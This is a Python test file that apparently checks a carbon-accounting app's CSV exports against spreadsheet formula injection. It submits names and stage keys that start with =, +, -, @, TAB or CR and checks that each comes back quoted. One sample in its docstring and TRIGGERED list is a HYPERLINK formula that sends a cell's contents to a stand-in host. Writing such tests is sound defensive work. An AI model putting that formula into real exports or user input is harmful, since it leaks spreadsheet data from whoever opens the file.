"""No CSV export writes a cell a spreadsheet would execute (OWASP "CSV Injection").

`export.to_csv` is the only CSV writer in app/ and its docstring targets spreadsheets, yet
it wrote user text verbatim: an investee named '=HYPERLINK("http://x.invalid/?d="&A1,
"open")' became the cell `lines[0],investee` of /export/pcaf?format=csv, and an LCA stage
named '+INJ' became the FIELD cell of /export/lca, since a payload key the user chose is a
path segment. A text cell that starts with =, +, -, @, TAB or CR now starts with a single
quote, in every column. Numbers keep their sign: a number is never text, and a string
that is a plain number ("-3") is a number to the spreadsheet too, so it is left alone.
"""
import csv
import io

from app.reports.export import to_csv
from tests.finite_util import (  # noqa: F401  (fixtures)
    activity, factor, fenv, finite_migrated, period)

TRIGGERED = ('=HYPERLINK("http://x.invalid/?d="&A1,"open")', "+1+1", "-1+1", "@SUM(1,1)",
             "\t=1+1", "\r=1+1")
TRIGGER_CHARS = ("=", "+", "-", "@", "\t", "\r")


def _rows(text):
    return list(csv.reader(io.StringIO(text)))


def _position(e, name):
    r = e.c.post("/finance/positions", headers=e.hdr, params={
        "investee_name": name, "asset_class": "listed_equity", "currency": "EUR",
        "outstanding_amount": 10, "attribution_denominator": 100,
        "investee_scope1_tco2e": 1, "investee_scope2_tco2e": 1})
    assert r.status_code == 200, r.text


def test_an_investee_name_that_starts_like_a_formula_is_exported_as_text(fenv):
    for name in TRIGGERED + ("Plain name",):
        _position(fenv, name)
    r = fenv.c.get("/export/pcaf", headers=fenv.hdr, params={"format": "csv"})
    assert r.status_code == 200, r.text
    shown = sorted(row[2] for row in _rows(r.text) if row[1:2] == ["investee"])
    # Each triggered name comes back whole, one quote in front; the control verbatim.
    assert shown == sorted(["'" + n for n in TRIGGERED] + ["Plain name"])


def test_user_text_in_any_column_never_starts_a_cell_with_a_trigger(fenv):
    """An LCA stage is a payload KEY (the field column), its name and functional unit are
    values, and the SECR intensity unit comes from the request itself."""
    kwh = factor(fenv, category="electricity", unit="kWh", value=0.5)
    lca = fenv.c.post("/lca/assessments", headers=fenv.hdr, params={
        "name": "=INJ_LCA+1", "standard": "iso_14067", "functional_unit": "@INJ_FU"})
    assert lca.status_code == 200, lca.text
    for stage in ("+INJ_STAGE", "A1-A3"):                     # A1-A3: the control
        it = fenv.c.post(f"/lca/assessments/{lca.json()['id']}/items", headers=fenv.hdr,
                         params={"stage": stage, "quantity": 2, "unit": "kWh",
                                 "factor_id": kwh})
        assert it.status_code == 200, it.text
    pid = period(fenv)
    activity(fenv, kwh, 10.0, category="electricity", unit="kWh")
    run = fenv.c.post("/calculate/run", headers=fenv.hdr,
                      params={"reporting_period_id": pid})
    assert run.status_code == 200, run.text
    exports = {
        "lca": fenv.c.get("/export/lca", headers=fenv.hdr, params={
            "format": "csv", "assessment_id": lca.json()["id"]}),
        "secr": fenv.c.get("/export/secr", headers=fenv.hdr, params={
            "format": "csv", "intensity_denominator": 10,
            "intensity_denominator_unit": "-INJ_UNIT+1"}),
    }
    for key, r in exports.items():
        assert r.status_code == 200, (key, r.text)
    cells = [(key, cell) for key, r in exports.items() for row in _rows(r.text)
             for cell in row]
    mine = [(k, c) for k, c in cells if "INJ_" in c]
    seen = {tag for _, c in mine for tag in ("INJ_LCA", "INJ_FU", "INJ_STAGE", "INJ_UNIT")
            if tag in c}
    assert seen == {"INJ_LCA", "INJ_FU", "INJ_STAGE", "INJ_UNIT"}, mine
    # No cell starts with a trigger; where the user's text starts a cell, it is the whole
    # text behind one quote (a stage key starts the field cell of its own row).
    assert [(k, c) for k, c in cells if c.startswith(TRIGGER_CHARS)] == []
    assert {"'=INJ_LCA+1", "'@INJ_FU"} <= {c for _, c in mine}
    assert any(c.startswith("'+INJ_STAGE") for k, c in mine if k == "lca")
    # The control stage is written as typed, at the start of its cell.
    assert any(c.startswith("A1-A3") for _, c in cells)


def test_numbers_keep_their_sign_and_only_text_is_neutralised():
    text = to_csv({"n": {"neg": -1.5, "int": -2, "zero": -0.0, "flag": True,
                         "num_text": "-3", "sci_text": "+1e-05", "formula": "-1+1",
                         "listed": ["=A1"], "ok": "kg CO2e"}})
    got = {row[1]: row[2] for row in _rows(text)}
    assert got == {"field": "value", "neg": "-1.5", "int": "-2", "zero": "-0.0",
                   "flag": "True", "num_text": "-3", "sci_text": "+1e-05",
                   "formula": "'-1+1", "listed[0]": "'=A1", "ok": "kg CO2e"}
